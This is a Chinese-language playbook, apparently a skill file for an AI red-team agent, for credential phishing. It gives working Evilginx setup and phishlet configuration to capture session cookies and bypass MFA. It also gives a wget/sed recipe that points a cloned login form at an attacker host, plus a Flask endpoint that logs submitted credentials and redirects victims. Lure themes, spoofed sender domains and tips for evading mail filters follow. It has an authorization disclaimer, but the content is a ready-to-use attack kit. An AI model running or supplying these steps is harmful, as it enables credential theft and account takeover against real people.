---
name: phishing-evilginx
description: 钓鱼与反代取凭据：Evilginx 中间人抓 cookie、克隆登录页、邮件与投递诱饵，含绕过 MFA 的会话劫持
whenToUse: 需要拿账号权限但爆破无果，或目标开了 MFA 但有可钓鱼的 Web 登录入口
role: exploit
enabled: true
---

# 钓鱼与反代取凭据

**红线**：只对授权靶标、只钓授权范围内的账号。钓鱼域名与页面必须在你可控的基础设施上。

## 两条路线

| 路线 | 能拿到 | 适用 |
| --- | --- | --- |
| 静态克隆页 | 明文口令（MFA 过不了） | 无 MFA 的站点 |
| **Evilginx 反代** | 口令 + **有效 cookie**（直接绕过 MFA） | 有 MFA，首选 |

## 一、Evilginx 反代（核心手法）

原理：用户访问你的域名 → 你代理到真实站点 → 双向转发 → 用户登录成功后 cookie 落在你这里。

### 1.1 准备

1. 一个**看起来合理**的域名（含目标名但不完全一致）
2. 该域名的有效 TLS 证书（Let's Encrypt 即可）
3. 一台公网 VPS

```bash
# 装 Evilginx（3.x）
git clone https://github.com/kgretzky/evilginx2 && cd evilginx2 && make
```

### 1.2 配置 phishlet（针对目标的登录流程）

```yaml
name: 'target-app'
author: '<YOU>'
proxy_hosts:
  - { phish_sub: 'login', orig_sub: 'login', domain: '<REAL_DOMAIN>', session: true, is_landing: true }
auth_tokens:
  - { domain: '<REAL_DOMAIN>', keys: ['session_id', 'auth_token'] }
credentials:
  username: { key: 'username', search: '(".*?")' }
  password: { key: 'password', search: '(".*?")' }
login:
  - { domain: '<REAL_DOMAIN>', path: '/login' }
```

### 1.3 起钓
```
phishlets hostname <phishlet> <YOUR_DOMAIN>
phishlets enable <phishlet>
lures create <phishlet>
lures get-url 0
```

**会话拿到后**：在 Evilginx 里看到捕获的 cookie，导入浏览器（Cookie-Editor 扩展）即可免密登录。

## 二、静态克隆（无 MFA 场景）

```bash
# 整站克隆
wget --mirror --convert-links --page-requisites -P ./site <REAL_URL>

# 把登录表单的 action 改成自己的接收端
sed -i 's|<form[^>]*action="[^"]*"|<form action="https://<YOUR_HOST>/collect" method="POST"|' ./site/login.html
```

**接收端**（最小可用）：
```python
# Flask 收集并跳回真实站点，降低用户怀疑
@app.route('/collect', methods=['POST'])
def collect():
    open('creds.txt','a').write(f"{request.form}\n")
    return redirect(REAL_LOGIN_URL)
```

## 三、投递与前导诱饵

| 场景 | 诱饵 |
| --- | --- |
| 企业邮箱 | 假「HR 薪资调整」「IT 安全通知」主题 |
| 内部系统 | 假「密码即将过期，请重新验证」 |
| 微信/钉钉 | 假「文件已共享，请查看」链接 |
| 附件型 | 带链接的 PDF/Excel（双击才跳转） |

**关键细节**：
- 发件人域要**和真实域高度相似**（改一个字母或用 `-` 分隔）
- 优先用自己的 SMTP（不共享 IP 信誉），别用被滥用过的免费邮箱
- 邮件正文**别放附件**，只放链接（附件更容易被网关拦）
- 首次发送少量测试（5-10 封），确认不被拦再批量

## 四、MFA 相关

| 目标 MFA 类型 | 能否用反代绕过 | 说明 |
| --- | --- | --- |
| TOTP（验证码 APP） | ✅ 能 | 用户完成验证，cookie 归你 |
| SMS 验证码 | ✅ 能 | 同上 |
| Push 推送 | ✅ 能 | 用户自己点确认 |
| FIDO2 / 硬件密钥 | ❌ 不能 | 绑定源域名，反代无效 |

## 五、善后

1. 拿到 cookie 后**尽快使用**（会话有时效）
2. 用 `browser-automation` 或 `kimi-webbridge` 在真实浏览器里登录验证
3. 关掉钓鱼站点，删除收集的凭据文件

## 记录要求

- 成功登录后调 `redteam_asset_upsert`，provenance 记 `phishing-evilginx` 或 `phishing-clone`
- **不要记录**捕获到的明文口令细节，只记「某账号凭据已获取 + 可用于哪些系统」
- 钓鱼域名单独记一条基础设施资产